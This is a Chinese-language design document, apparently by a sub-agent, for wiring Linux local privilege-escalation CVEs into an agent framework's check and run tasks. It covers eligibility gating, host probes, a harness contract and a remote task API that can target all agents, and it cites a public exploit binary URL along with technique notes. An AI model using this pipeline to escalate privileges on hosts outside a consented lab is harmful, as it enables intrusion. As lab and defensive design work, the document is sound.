# Atomic-Lab Linux 本地提权 P0 深度集成设计

- 文档角色：linux-lpe-p0（子代理）｜调研 + 静态阅读 + 设计文档，**不运行任何 exploit、不对任何主机发包**
- 文档日期：2027-01（以仓库内文档时间线 2026-12 为基准，公开资料检索于 2027-01）
- 输入基线：`research/RESEARCH-LINUX-VULNS.md`（下称"底稿"）、`internal/linuxvuln/{catalog,eligibility,currenthost_linux,tools}.go`、`internal/agent/{privesc_run,privesc_gate,tasks,agent}.go`
- 范围：**仅隔离靶场技术设计**。本文不含任何武器化 exploit 源码、shellcode、载荷字节或可直接复制执行的攻击命令；公开 PoC 只以"名称 + URL + 成熟度"引用。文中 Go 片段是元数据/接口/伪代码，不是利用实现。
- 保密：未读取任何实验室 token / 凭据；文中不出现 token。

---

## 0. 摘要

### 0.1 覆盖清单（P0 七项 + P1 简表）

| # | CVE | 组件 | 类型 | 公开成熟度 | 仓库现状（静态阅读） | 建议接入形态 | 工作量 | 风险 | 一句话结论 |
|---:|---|---|---|---|---|---|---:|---|---|
| 1 | CVE-2021-3156 | sudo（sudoedit 参数解析） | userland LPE | 极高（Qualys + 多个 PoC） | 仅 `local_privesc_check` 一行 `sudoedit` 候选；无 Entry、无门控、无 harness | 新增 catalog Entry + `sudo_setuid` 特征 + 外部 wrapper | ~2.5 人日 | 低 | 影响面最大的确定性用户态 LPE，仓库只差一条元数据和一个 wrapper，**首选** |
| 2 | CVE-2024-1086 | nf_tables `nft_verdict_init` | kernel LPE | 极高（Notselwyn 通用 EXP，CISA KEV） | Entry/门控完整；无内置 harness；`tools.go` 已给 release 二进制 URL | **零 catalog 改动**；外部 wrapper 驱动 root shell + 可回滚 VM | ~1.75 人日 | 中（根后必 panic） | 门控已齐、只缺验收；但"拿到 root 后内核必 panic"会让任务结果在回传前丢失，必须配套预置标记与串口/快照取证 |
| 3 | CVE-2025-32463 | sudo `-R/--chroot` | userland LPE（配置依赖） | 高（Stratascale、多个 PoC、Metasploit） | Entry/门控已有；`sudoers_allows_chroot` 特征**当前无人填充** → 永远 unknown；无 harness | 补 best-effort 特征探测 + 外部 wrapper | ~2 人日 | 低-中（策略门不确定） | 1.9.14–1.9.17 的 `-R` 缺陷；与 1.8.8–1.9.17 的 `--host`（CVE-2025-32462）是两回事，已核实并分开写 |
| 4 | CVE-2026-23111 | nf_tables `nft_map_catchall_activate()` | kernel LPE（refcount UAF） | 高（≥3 个公开 EXP 仓库，均绑定 per-build offsets） | 完全缺失 | 新增 Entry（分支窗口门控）+ 新门控字段 + 超时扩展 + 外部 harness | ~4–4.5 人日 | 高 | 回归型 UAF，影响 2023-09 之后所有取了 CVE-2023-4244 修复的稳定分支；武器化受 IBT / RANDOM_KMALLOC_CACHES / 偏移表限制，P0 里最贵最险 |
| 5 | CVE-2026-31431 CopyFail | crypto `algif_aead` + `splice` | kernel LPE / 容器逃逸原语 | 极高（732 字节 Python，100% 确定性，CERT VU#260001） | 完全缺失 | 新增 Entry + `algif_aead_available` 特征 + 外部 Python harness | ~2–2.25 人日 | 低（不 panic） | 2017 年以来几乎所有发行版内核的 4 字节 page-cache 写，无竞态、不 panic、PoC 极简，**第二首选** |
| 6 | CVE-2026-43284 / CVE-2026-43500 Dirty Frag | xfrm ESP-in-UDP（esp4/esp6）与 rxrpc（rxkad） | kernel LPE 链 / 容器逃逸原语 | 高（V4bel 公开完整 write-up + exploit，CERT VU#980487） | 完全缺失 | 两条 Entry（ESP 与 rxrpc 各一）+ `RequiredConfigAnyOf` + 链式 harness | ~4–4.5 人日 | 中 | 与 CopyFail 同类不同路径：ESP 变体要 userns+CAP_NET_ADMIN、rxrpc 变体不要 userns 但依赖 `rxrpc.ko`；链式 harness 必须允许"先 ESP 失败再 rxrpc"且不能误报失败 |
| P1 | CVE-2021-33909 Sequoia | `fs/seq_file.c` | kernel LPE | 高（Qualys exploit.c + 多个 PoC） | 缺失 | Entry + 简门控（userns） | ~2 人日 | 中 | 旧内核（≤5.13.3）通用，需 userns + 超长路径；新内核已修复，价值随镜像老化递减 |
| P1 | CVE-2022-0185 fs_context | `fs/fs_context.c` | kernel LPE | 高（Crusaders of Rust，两个变体） | 缺失 | Entry + 门控（userns + legacy fs） | ~2 人日 | 中 | 5.1–5.16.1 的堆溢出，PoC 走 msg_msg 喷堆 → `modprobe_path`，与 `CONFIG_STATIC_USERMODEHELPER` 互斥 |
| P1 | CVE-2023-2640 / CVE-2023-32629 GameOver(lay) | Ubuntu OverlayFS（SAUCE 补丁） | kernel LPE（Ubuntu 专属） | 高（Wiz 披露，PoC 简单，有 Metasploit 模块） | 缺失 | 两条 Entry（Ubuntu 发行版门控）+ 外部 harness | ~1.5 人日 | 低-中 | 只影响 Ubuntu 22.04/23.04 等带 SAUCE 补丁的内核；主线不受影响，必须按发行版 ABI 而不是上游版本门控 |

### 0.2 最推荐先做的 2 个

1. **CVE-2021-3156 Baron Samedit**。理由：① 影响面最大且与内核无关（2011–2021 年几乎所有发行版的 sudo 都在窗口内）；② 利用确定性高、只崩 sudoedit 进程、不 panic、不需重启，最适合把"外部 harness → 根属主 marker → 任务结果"这条链路第一次跑通；③ 仓库已有 `sudoedit` 候选与 `sudo` 包采集，只差一条 Entry、一个 `PackageFixedSeries` 级联修复字段和一个 `sudo_setuid` 特征；④ 工作量 ~2.5 人日、风险低。
2. **CVE-2026-31431 CopyFail**。理由：① 2017 年以来全发行版内核通用（Ubuntu/Debian/RHEL/SUSE/Amazon Linux 均被点名或实测），是当前最具现实价值的 P0；② 公开 PoC 是 732 字节、Python 3.10+ 标准库、**100% 确定、无竞态、无 per-build offsets**，官方写明失败不 panic，且 page-cache 修改重启即清——靶场与验收成本最低；③ 只需新增一条 Entry + 一个 `algif_aead_available` 特征 + 薄 wrapper，~2.2 人日、风险低。
   - 说明：**CVE-2024-1086 建议作为第 0 步"零代码验收"并行做掉**（<1 人日，只写 wrapper），它能最快暴露现有框架在"内核 harness 超时 / 根后 panic / 结果丢失"上的缺口，但因其必 panic，不作为对外演示的首选。

### 0.3 关键结论（给主代理）

- 七项 P0 中，**只有 2024-1086 与 2025-32463 已有可用 Entry**；2021-3156 只有候选提示；2026 的三项（23111、31431、43284/43500）**完全没有元数据**。
- 现有门控有 **5 个必须补的表达能力缺口**（详见 §2）：① `PackageFixed` 是单调阈值，表达不了 "1.8.32 或 1.9.5p2"（3156 必需）；② `RequiredConfig`/`RequiredFeatures` 只有 AND，表达不了 "esp4 或 esp6"、"ESP 链或 rxrpc 链"；③ 没有"按稳定分支的引入/修复窗口"（23111 必需）；④ 宿主内核 release 是厂商 ABI 号（`5.15.0-174-generic`、`6.8.0-101-generic`），与上游 stable 号（`5.15.200`、`6.8.0-107`? 后者是 Ubuntu ABI）不可直接比较，需引入"内核上游基线版本"；⑤ `Features` 里没有任何 `algif_aead` / `esp4` / `rxrpc` / `sudo_setuid` / `sudoers_allows_chroot` 探测。
- 现有 `local_privesc_run` 有 **3 个会卡住内核 harness 的硬约束**：60s 固定超时（23111 公开 EXP 需 2–3 分钟）、512KiB 输出上限（可接受）、**结果只在 harness 退出后才回传**（1086 根后 panic 会丢结果）。建议增加 per-CVE 超时、运行前写本地 journal、环境变量 nonce、根属主 marker 二次校验。
- `local_privesc_check` 目前**不会为** 23111、31431、43284、43500 生成候选（`tasks.go:208–239` 是硬编码列表），必须补候选规则（或改为 catalog 驱动，见 §2.4）。

---

## 1. 仓库接口事实速查（静态阅读结论，带行号）

> 所有行号以当前工作区文件为准；本次未运行 `go test` / 未构建二进制，全部为源码阅读结论。

### 1.1 `linuxvuln.Entry` 字段 → 门控语义（`catalog.go:7–54`、`eligibility.go`）

| 字段 | JSON | 语义 | Evaluate 行为（`eligibility.go` 行号） |
|---|---|---|---|
| `ID` / `CVE` / `Name` / `Year` / `Component` / `Category` / `Affected` / `Preconditions` / `Confidence` / `Sources` / `ExploitSupport` | 同名小写 | 纯元数据 | 不参与门控；`Sources`/`ExploitSupport` 仅展示。`ExploitSupport` 由 `supportFor(id)` 按 ID 硬编码生成（56–77） |
| `LocalPrivesc` | `local_privesc` | 是否进入本地提权执行面 | `resolvePrivescCVE` 只接受 `LocalPrivesc=true` 的条目（`privesc_run.go:34–44`） |
| `RemoteService` / `LabOnly` | — | 展示/分类 | 不参与门控 |
| `Arch` | `arch` | 支持的 GOARCH 集合 | 不匹配 → **ineligible**；未上报 → unknown（93–102） |
| `KernelMin` / `KernelMax` | — | 宿主 `KernelRelease` 的闭区间 | 用 `compareBound` 自然序比较；`KernelMax "5.16"` 接受 `5.16.11`（104–132） |
| `KernelFixed` | — | 上游修复版本；**仅对同 major.minor 序列生效**（`sameMajorMinor`） | 同序列且 `host >= fixed` → ineligible（122–127） |
| `GLIBCMin/Max/Fixed` | — | 同上，作用于 `HostInfo.GLIBCVersion` | `GLIBCFixed` 也是同序列作用域（152–157） |
| `Package` + `PackageMin/Max/Fixed` | — | 作用于 `HostInfo.Packages[Package]` | **`PackageFixed` 是单调阈值**：`host >= fixed` 即判定已修复（182–187）——这是 3156 的建模障碍 |
| `RequiredConfig` | — | 内核 `CONFIG_*` **全部**必须为真（AND） | 未上报 → unknown；为 false → ineligible（195–205） |
| `ExcludedConfig` + `ExcludedConfigMinKernel` | — | 这些 CONFIG 必须为假；仅在内核 ≥ 阈值时评估 | 未上报 → unknown；为真 → ineligible（208–229）。1086 用它表达 `CONFIG_INIT_ON_ALLOC_DEFAULT_ON`（≥6.4 才评估） |
| `RequiredFeatures` | — | `HostInfo.Features[k]` **全部**为真（AND） | 缺失 → unknown；false → ineligible（232–242） |
| `TestedDistros` | — | `"<id> <version>"` 列表 | 不在集合内 → **unknown**（不否决），理由"vendor backport/fix status is unconfirmed"（279–292） |
| `DistroFixes` | map | key `"<id> <version>"` → 修复版本列表；只与主版本源（包 / glibc / 内核）的同上游前缀比较 | 命中且 `host >= fixed` → ineligible；命中且低于 → pass（245–276） |
| `SideEffects` / `Reliability` / `RiskOfCrash` / `NeedsReboot` / `NeedsRoot` | — | 运营提示 | 通过 `entryNotes` 拼进 reasons，不参与判定（306–324） |

判定优先级：任一 fail → **ineligible**；否则任一 uncertain → **unknown**；否则 **eligible**（295–302）。`eligible` 只表示"命中人工整理的版本门"，不等于可利用。

### 1.2 版本比较器（`eligibility.go:431–600`）

- `versionTokens("1.9.15p5-3ubuntu5.24.04.1")` → `[1 9 15 p 5 3 ubuntu 5 24 04 1]`；数字段按数值比、字母段按小写字典序、`~` 最低、数字段排在字母段之后、前缀短者更小（`compareVersionTokens`）。
- `compareBound(host, bound)`：bound 的 token 全部相等即返回 0（所以 `KernelMax "6.6"` 接受 `6.6.11`；`"5.15.0-101"` 被 `"5.15.0-101-generic"` 命中）。
- `sameMajorMinor` 取前两个**数字** token：`5.15.0-174-generic` 的 major.minor 是 `5.15`，`5.15.200` 也是 `5.15` → 参与同序列修复比较。
- `sameUpstreamPrefix` 取第一个 `-` 之前：`5.15.0-174-generic` → `5.15.0`；`5.15.0-174` → `5.15.0` → 同前缀，DistroFixes 生效。
- **重要边界**：Ubuntu 的 ABI 号 `5.15.0-174-generic` 与上游 stable 号 `5.15.200` 不在同一编号空间（`5.15.0-174` 的 upstream base 实际是 5.15.1xx）。直接把 `KernelFixed: ["5.15.200"]` 用在 Ubuntu 主机上，`compareBound("5.15.0-174-generic","5.15.200")` 得 `0 < 200` → 永远"窗口内"，只能靠 `DistroFixes` 兜底；而 `KernelMin: "5.15.121"` 会把 `5.15.0-174-generic` 误判为"低于最小受影响版本"。**结论：上游分支窗口必须用"内核上游基线版本"比较（§2.2），不能直接喂 `KernelRelease`。**

### 1.3 `HostInfo` 与 `CurrentHost`（`currenthost_linux.go`）

| 事实 | 来源 | 备注 |
|---|---|---|
| `GOOS`/`GOARCH` | `runtime` | — |
| `KernelRelease` | `/proc/sys/kernel/osrelease` | 厂商 ABI 字符串 |
| `DistroID`/`DistroVersion` | `/etc/os-release` 的 `ID`/`VERSION_ID`（小写 ID） | 71–96 |
| `GLIBCVersion` | `ldd --version`，回退到直接执行 `libc.so.6`；2s 超时 | 113–131 |
| `Configs` | `/proc/config.gz` → `/boot/config-<release>` → `/lib/modules/<release>/build/.config` | **只采集 `probedConfigs` 的 9 个键**（24–34）：`USER_NS`、`NF_TABLES`、`INIT_ON_ALLOC_DEFAULT_ON`、`OVERLAY_FS`、`FUSE_FS`、`IO_URING`、`IKCONFIG`、`IKCONFIG_PROC`、`STATIC_USERMODEHELPER`。**没有** `CRYPTO_USER_API_AEAD`/`XFRM_USER`/`INET_ESP`/`INET6_ESP`/`AF_RXRPC` |
| `Features` | `probeFeatures()`（209–220） | 只写 5 个：`pkexec_setuid`、`suid_glibc_binary`、`unprivileged_userns`、`fuse`、`io_uring_enabled`；`sudoers_allow_all_except_root` 仅在**正面读到** `(ALL, !root)` 规则时才写入 true（否则键缺失 = unknown） |
| `Packages` | `/var/lib/dpkg/status` 的 `watchedDpkgPackages`（sudo→sudo；policykit-1/pkexec/polkitd→polkit）；否则 `rpm -q sudo polkit polkitd` | 38–48、339–411。**没有**内核镜像包 |

`unprivileged_userns` 的判定（272–284）：`/proc/sys/kernel/unprivileged_userns_clone == 0` 或 `user.max_user_namespaces <= 0` 才返回 false；**没有检查 Ubuntu 24.04 的 `kernel.apparmor_restrict_unprivileged_userns`**（该 sysctl 存在时默认 1，会阻止非特权 userns 创建，除非 AppArmor profile 允许）→ 对 23111 / DirtyFrag-ESP 会产生"误报为可用"。

`hasSudoersNegatedRootRule`（295–335）只能读世界可读的 sudoers；常规 `0440 root:root` 下读不到，因此 `sudoers_allow_all_except_root` 在非 root 运行场景基本永远缺失 → 该特征对 2019-14287 实际是"unknown 常驻"。**同理，任何依赖读 sudoers 的新特征都不可靠**，32463 需要另想办法（§3.3）。

### 1.4 `local_privesc_check`（`tasks.go:195–255`）

- 输入：`OSReleasePath`、`KernelReleasePath`/`Kernel`、`DpkgStatusPath` 配置。
- 硬编码候选：
  - 内核 2.6.22 ≤ v < 4.8.4 → `dirtycow` CVE-2016-5195（不在 catalog）
  - 内核 < 5.1.17 → `ptrace_traceme` CVE-2019-13272（不在 catalog）
  - `dirtyPipeKernelCandidate` → `dirty_pipe` CVE-2022-0847
  - 5.0 ≤ v < 6.9 → `nf_tables_2024_1086` CVE-2024-1086
  - 5.0 ≤ v < 6.3.2 → `nf_tables_2023_32233`
  - 5.11 ≤ v < 6.3 → `overlayfs_2023_0386`
  - `osID` 可读时**无条件**追加 5 条：`pwnkit` CVE-2021-4034、`sudo_uid_neg1` CVE-2019-14287、**`sudoedit` CVE-2021-3156（Reason 只有一句"verify installed sudo package version manually"）**、`glibc_tunables` CVE-2023-4911、`sudo_chroot` CVE-2025-32463
  - dpkg 包命中：`openssh_regresshion_pkg` CVE-2024-6387、`xz_backdoor_pkg` CVE-2024-3094
- 最后 `applyPrivescGate(&res, a.privescCurrentHost())`（253）给每个候选挂 `eligibility{verdict,reasons}`：按 CVE 查 `Catalog()` 索引（`privesc_gate.go:26–39`），命中则 `Evaluate`；未命中 → `unknown` + "no structured catalog entry"。
- **所以：只要把 CVE-2021-3156 加进 catalog，现有 `sudoedit` 候选的 eligibility 会自动从"无结构条目"升级为结构化判定，无需改 tasks.go。** 其余 2026 项必须新增候选。
- 输出结构：`privescCheckResult{os, os_version, kernel, software, candidates[{id,cve,name,confidence,reason,eligibility}], note}`。

### 1.5 `local_privesc_run`（`privesc_run.go`）

流程（行号）：

1. `EnablePrivescRun` 为 false → `ERR_PRIVESC_RUN_DISABLED`（51–53）。
2. `privescRunMu` 全局互斥，同一 Agent 进程串行（54–55）。
3. payload 反序列化到 `{cve, id}`；`resolvePrivescCVE` 以 `strings.EqualFold` 匹配 `e.CVE` 或 `e.ID`，**要求 `LocalPrivesc=true`**（56–65）。
4. `runBuiltinPrivesc`：CVE-2022-0847 / 2021-4034 / 2019-14287 有内置；其余返回 `handled=false`（`builtin_privesc_linux_dispatch.go:20–32`）。
5. `PrivescHarnessDir` 为空 → `ERR_LAB_HARNESS_REQUIRED`。候选文件名仅 `CVE-XXXX-YYYY` 或 `CVE-XXXX-YYYY.exe`（74–75）；用 `os.Lstat` 要求 `Mode().IsRegular()`——**符号链接会被跳过**；非 Windows 还要求任一可执行位（80–82）。
6. `exec.CommandContext(ctx, 60s)`，**无参数**、`cmd.Dir = dir`、不经 shell（89–93）。
7. stdout+stderr 合并写入 `os.CreateTemp("", "atomic-lab-harness-*.log")`，`WaitDelay=2s`，读上限 `512<<10`（97–110）。
8. 超时/取消 → `ERR_TIMEOUT` / `ERR_CANCELLED`（111–117）；**此时不返回已捕获的 output**，结果 JSON 只有 `{error, code}`。
9. 非零退出 → status `error`、code `ERR_HARNESS_FAILED`，result = `{cve, harness, exit_code, output, error, eligibility, eligibility_note}`（124–131）。
10. 退出 0 → status `ok`、code `""`，result = `{cve, harness, exit_code:0, output, note, eligibility, eligibility_note}`（133–134）。
11. eligibility 仅 advisory，**不阻断**执行（122–123）。

**硬约束小结**：单文件、无参数、无 TTY、stdin 未设置（`/dev/null`）、cwd=harness 目录、继承 Agent 环境变量（`cmd.Env` 为 nil）、60s 硬超时、结果退出后才产生、只杀直接子进程（`WaitDelay` 只影响管道清理；因为用的是真实文件，若 harness fork 了后台 root shell 会残留）。

### 1.6 入口与开关

- Agent 启动参数：`--enable-privesc-run`（env `ATOMIC_ENABLE_PRIVESC_RUN`）、`--privesc-harness-dir`（env `ATOMIC_PRIVESC_HARNESS_DIR`），`cmd/agent/main.go:67–68`。
- API 白名单：`local_privesc_check`、`local_privesc_run` 均在 `internal/api/api.go:405` 的 `allowedTaskTypes`；创建任务 `POST /api/v1/tasks`，body 为 `createTaskRequest{id?, type, payload, priority(0–100), target_selector, ttl_seconds(0–86400), idempotency_key?}`（`api.go:384–396、400–420`）；`target_selector` 可为 agent id 或 `all`（459–487）。
- Tox 通道**不暴露** `local_privesc_run`（`internal/toxnet/command.go:222–228`）→ 必须走 HTTP API/管理台创建任务。
- 能力上报 `caps` 里始终包含 `local_privesc_run`（`agent.go:339`），但未开启开关时执行会被拒。

### 1.7 `tools.go` 现有外部工具（与本任务相关）

| ID | 内容 | 对本次设计的含义 |
|---|---|---|
| `CVE-2024-1086`（40–46） | `ReleaseURL: https://github.com/Notselwyn/CVE-2024-1086/releases/download/v1.0.0/exploit`；`AtomicLabUse` 写"改名放入 `PrivescHarnessDir/CVE-2024-1086`" | 现成外部 harness，**但裸二进制需要 stdin 驱动 root shell**，见 §3.2 |
| `CVE-2022-0847` | 第三方 PoC 参考 | 已有内置 harness |
| `linux-exploit-suggester` / `linux-smart-enumeration` / `traitor` / `xairy` | 枚举/参考 | 只读辅助，不改 |

---

## 2. 通用集成设计（跨 CVE 的元模型）

> 本节是 3.x 各条目的公共底座：先定字段、采集、harness 契约，再逐条填内容。所有改动保持"新增字段全部 `omitempty`、旧 JSON/旧调用方零影响"。

### 2.1 `Entry` 字段扩展提案（`catalog.go` + `eligibility.go`）

现有字段不够用的 4 个点，各配一个最小扩展：

```go
// 新增：按稳定分支的受影响窗口（作用于 HostInfo.KernelBase，不是 KernelRelease）
type BranchWindow struct {
    Series string `json:"series"` // "5.15" / "6.1" / "6.6" ...
    Min    string `json:"min"`    // 该分支首个受影响版本（含），如 "5.15.121"
    Fixed  string `json:"fixed"`  // 该分支首个修复版本（含即已修），如 "5.15.200"
}

type Entry struct {
    // …… 原有字段不变 ……

    // (1) 多分支级联修复：每个阈值只对本 major.minor 序列生效，语义同 KernelFixed/GLIBCFixed。
    //     不能改 PackageFixed 的单调语义（PwnKit 的 PackageFixed:["0.120"] 依赖单调）。
    PackageFixedSeries []string `json:"package_fixed_series,omitempty"`

    // (2) OR 语义：至少一个为真/已上报为真即可；全部"已上报为假"才 ineligible；全缺失 → unknown。
    RequiredConfigAnyOf   []string `json:"required_config_any_of,omitempty"`
    RequiredFeaturesAnyOf []string `json:"required_features_any_of,omitempty"`

    // (3) 上游稳定分支窗口（对 HostInfo.KernelBase 评估；Base 缺失 → unknown）
    KernelBranches []BranchWindow `json:"kernel_branches,omitempty"`

    // (4) 排除特征：已上报为真 → ineligible（如 CONFIG_X86_KERNEL_IBT 已有 ExcludedConfig 可用，此字段留给 Features）
    ExcludedFeatures []string `json:"excluded_features,omitempty"`
}
```

`Evaluate` 增补伪代码：

```go
// (1) 位置：package window 之后（eligibility.go:192 之后）
for _, f := range entry.PackageFixedSeries {
    if sameMajorMinor(v, f) && compareBound(v, f) >= 0 {
        bad("package %s %s is at or above the fixed release %s for its series", entry.Package, v, f)
        pfail = true
    }
}
if !pfail && len(entry.PackageFixedSeries) > 0 {
    ok("package %s %s is below every series-scoped fix %v", entry.Package, v, entry.PackageFixedSeries)
}

// (2) RequiredConfigAnyOf / RequiredFeaturesAnyOf：三值 OR
func evalAnyOf(names []string, m map[string]bool) (passed, failed, uncertain bool) {
    for _, n := range names {
        v, reported := m[n]
        if !reported { uncertain = true; continue }
        if v { passed = true }
        if !v { failed = true }
    }
    return passed, failed && !passed, uncertain
}
// 任一 true → pass；全部 false → bad；否则 unknown

// (3) KernelBranches：作用于 host.KernelBase
base := strings.TrimSpace(host.KernelBase)
if len(entry.KernelBranches) > 0 {
    switch {
    case base == "":
        unk("kernel upstream base version was not reported; branch windows cannot be evaluated")
    default:
        matched, decided := false, false
        for _, w := range entry.KernelBranches {
            if !sameMajorMinor(base, w.Series+"") { continue } // 比较 major.minor 段
            matched = true
            switch {
            case w.Fixed != "" && compareBound(base, w.Fixed) >= 0:
                bad("kernel base %s is at or above the fixed release %s for series %s", base, w.Fixed, w.Series); decided = true
            case w.Min != "" && compareBound(base, w.Min) < 0:
                bad("kernel base %s predates the introduction %s for series %s", base, w.Min, w.Series); decided = true
            default:
                ok("kernel base %s is inside the affected window of series %s ([%s, %s))", base, w.Series, w.Min, w.Fixed)
            }
        }
        if !matched {
            // 该 series 未被建模：不能断言安全，按 unknown 处理（保守）
            unk("kernel series of base %s is not modeled by kernel_branches; vendor status unconfirmed", base)
        } else if decided { /* fail 已记 */ }
    }
}
```

`KernelBranches` 的语义约定（写进 `Entry` 注释与 `eligibility_test.go`）：

- `base` 落在某分支且 `Min <= base < Fixed` → 该条 pass；
- `base >= Fixed` 或 `base < Min` → **ineligible**（已修 / 尚未引入，都是确定性结论）；
- `base` 的 series 不在 `KernelBranches` 里 → **unknown**（不能默认不受影响）；
- `HostInfo.KernelBase == ""` → **unknown**；
- 与现有 `KernelMin/Max/KernelFixed` 可同时存在：前者面向上游基线，后者面向 `KernelRelease`（保留向后兼容，新条目建议只用 `KernelBranches` + `DistroFixes` + `TestedDistros`）。

### 2.2 `HostInfo` 与只读采集扩展（`currenthost_linux.go`）

```go
type HostInfo struct {
    // …… 原有字段 ……
    KernelBase       string `json:"kernel_base,omitempty"`        // 上游基线版本，如 "5.15.140" / "6.1.140"
    KernelBaseSource string `json:"kernel_base_source,omitempty"` // "version_signature" | "kernel_package" | "release"
    KernelPkgVersion string `json:"kernel_pkg_version,omitempty"` // dpkg linux-image-<release> 的 Version（原始串）
    ModulesAvailable map[string]bool `json:"modules_available,omitempty"` // 可选：内核模块/内建可用性
}
```

**KernelBase 解析顺序（只读、无外部命令优先）**：

1. Ubuntu：`/proc/version_signature`，格式 `Ubuntu 5.15.0-101.111-generic 5.15.140`，取最后一个字段 → `5.15.140`（`KernelBaseSource="version_signature"`）。该文件是内核导出的只读伪文件，非 root 可读。
2. Debian：`/var/lib/dpkg/status` 中 `Package: linux-image-<KernelRelease>`（或 `linux-image-amd64`）的 `Version:`，去掉 Debian revision（`6.1.140-1` → `6.1.140`）→ `KernelBaseSource="kernel_package"`。注意 `uname -r` 的 `6.1.0-27-amd64` 本身不可用。
3. 其它（含上游/自编内核、Alpine `6.6.36-0-lts`）：若 `KernelRelease` 形如 `^\d+\.\d+\.\d+` 且不含 `-generic/-amd64/-el\d` 之类厂商后缀 → 直接取前三段；否则留空（→ `KernelBranches` 走 unknown，由 `DistroFixes` 决定）。

**`probedConfigs` 新增（全部只读、同一条读取路径）**：

```go
var probedConfigs = []string{
    // 原有 9 个……
    "CONFIG_CRYPTO_USER_API", "CONFIG_CRYPTO_USER_API_AEAD", "CONFIG_CRYPTO_USER_API_SKCIPHER",
    "CONFIG_CRYPTO_AUTHENC", "CONFIG_CRYPTO_FCRYPT", "CONFIG_KEYS",
    "CONFIG_XFRM", "CONFIG_XFRM_USER", "CONFIG_INET_ESP", "CONFIG_INET6_ESP",
    "CONFIG_AF_RXRPC", "CONFIG_AF_RXRPC_IPV6",
    "CONFIG_X86_KERNEL_IBT", "CONFIG_RANDOM_KMALLOC_CACHES",
    "CONFIG_STATIC_USERMODEHELPER", // 已有
}
```

注意：读不到 config（Ubuntu 常见：无 `/proc/config.gz` 且 `/boot/config-*` 不可读）时键缺失 → 走 unknown，不误判。内建（`=y`）与模块（`=m`）都按 true 处理（`readKernelConfigs` 现逻辑已如此）。

**`probeFeatures` 新增（全部只读；"可用"= 已加载 或 内建 或 `modules.dep/modules.alias` 有记录）**：

| 特征键 | 探测方法 | 服务于 |
|---|---|---|
| `sudo_setuid` | `isSetuidRegular("/usr/bin/sudo") || isSetuidRegular("/bin/sudo")` | 3156 |
| `sudoers_allows_chroot` | best-effort：读 `/etc/sudoers`、`/etc/sudoers.d/*`（最多 64 个、跳过 `.`/`~`）扫 `runchroot` / `CHROOT=`；仅在正面命中时写 true。**非 root 一般读不到 → 键缺失 → unknown** | 32463 |
| `apparmor_restrict_userns` | 读 `/proc/sys/kernel/apparmor_restrict_unprivileged_userns`；存在且为 `1` → true | 23111、DirtyFrag-ESP、0185、33909 |
| `algif_aead_available` | `/sys/module/algif_aead` 存在，或 `/lib/modules/<release>/modules.builtin` 含 `algif_aead`，或 `modules.dep`/`modules.alias` 含 `algif_aead` | 31431 |
| `esp4_available` / `esp6_available` | 同上匹配 `esp4` / `esp6`（`modules.alias` 里是 `esp4`；内建看 `CONFIG_INET_ESP`） | 43284 |
| `rxrpc_available` / `rxrpc_loaded` | 同上匹配 `rxrpc`；`/sys/module/rxrpc` 为已加载 | 43500 |
| `xfrm_user_available` | 同上匹配 `xfrm_user`（`CONFIG_XFRM_USER`） | 43284 |
| `ib_present`/`ibt`? | 不需要单独特征，直接用 `ExcludedConfig: ["CONFIG_X86_KERNEL_IBT"]` | 23111 |

并修正 `unprivilegedUsernsAllowed()`：

```go
func unprivilegedUsernsAllowed() bool {
    if data, err := os.ReadFile("/proc/sys/kernel/apparmor_restrict_unprivileged_userns"); err == nil {
        if strings.TrimSpace(string(data)) == "1" { return false } // Ubuntu 24.04+ 默认
    }
    // 原有 unprivileged_userns_clone / max_user_namespaces 判断……
}
```

> 注意：`apparmor_restrict_unprivileged_userns=1` 并不等于"绝对不可用"（有 profile 的进程例外，例如已 profile 化的服务），但对 Agent 当前 shell 上下文而言等价于"大概率 EPERM"。因此判定为 false（`unprivileged_userns=false`）会让门控给出确定结论；若运维确认 profile 允许，可在靶场把该 sysctl 置 0 再测。

**包采集**：`watchedDpkgPackages`/`watchedRPMPackages` 已含 `sudo`，3156/32463 无需新增包；仅需在 `readDpkgVersions` 的 flush 阶段额外记录 `linux-image-<release>` 版本用于 `KernelPkgVersion`（或者单独一个小函数 `kernelPackageVersion(release)`，避免污染 `watchedDpkgPackages` 语义）。

### 2.3 外部 harness 契约（`PrivescHarnessDir/<CVE>`）

> 现状：Agent 只认文件名、可执行位、退出码与合并输出；没有参数、没有结构化校验。下面是**在不破坏现有行为的前提下**建议的契约，以及需要的最小代码改动。

**A. 文件布局（运维侧）**

```
<PrivescHarnessDir>/
  CVE-2021-3156            # 可执行 wrapper（#!/bin/sh 或 #!/usr/bin/env python3），非符号链接
  CVE-2021-3156.d/         # 同目录私有资产：真实 PoC 二进制、配置、偏移表
  CVE-2024-1086
  ...
```

- 必须是**普通文件 + 可执行位**（`Lstat` + `IsRegular`），**不能是符号链接**（会被静默跳过并最终报 `ERR_LAB_HARNESS_REQUIRED`）；`<CVE>.exe` 仅作兼容名。
- 运行 cwd = `PrivescHarnessDir`；wrapper 应用 `$(dirname "$0")` 定位自身资产，不要依赖 cwd。
- harness 以 Agent 当前用户（非特权）运行；不要让 harness 依赖 root 才能启动。
- 若 harness 需要 root shell 之外的"第二次执行"，由 wrapper 自己完成（见下）。

**B. 输入（新增最小改动）**

现状 `exec.CommandContext(ctx, path)` 无参数、`cmd.Env=nil`。建议在 `privesc_run.go:91` 之后加：

```go
nonce := randomHex(16) // 每次运行独立
cmd.Env = append(os.Environ(),
    "ATOMIC_LAB_CVE="+cve,
    "ATOMIC_LAB_RUN_NONCE="+nonce,
    "ATOMIC_LAB_PROOF_DIR="+proofDir,
)
```

- harness **不读 argv**，只读 env；无 env 时（人工手跑）用 `manual` 兜底。
- `proofDir`：`os.MkdirTemp("", "atomic-lab-proof-*")`，权限 0700，属主=Agent 用户；root 子进程可写；校验时 `os.Lstat` + `info.Sys().(*syscall.Stat_t).Uid == 0` + 非常规文件拒绝。

**C. 输出约定**

- stdout/stderr 合并落盘，上限 512KiB（超出截断，不报错）——wrapper 应把关键行放**最后**或单独写结果文件，避免被截断。
- 约定最后一行机器可读标记（单行、无换行符内嵌）：

```text
ATOMIC_LAB_RESULT {"cve":"CVE-2024-1086","root":true,"uid":0,"euid":0,"proof":"uid=0(root) gid=0(root) groups=0(root)","marker":"/tmp/atomic-lab-proof-xxxx/pwned","side_effects":["kernel_panic_expected"],"reboot_required":true,"attempts":1}
```

- 建议 Agent 侧加一个 `parseHarnessResult(output)`：取最后一条 `ATOMIC_LAB_RESULT ` 前缀行 → json.Unmarshal → 写入 result 的 `harness_result` 字段；解析失败不影响退出码语义（只是缺失结构化字段）。
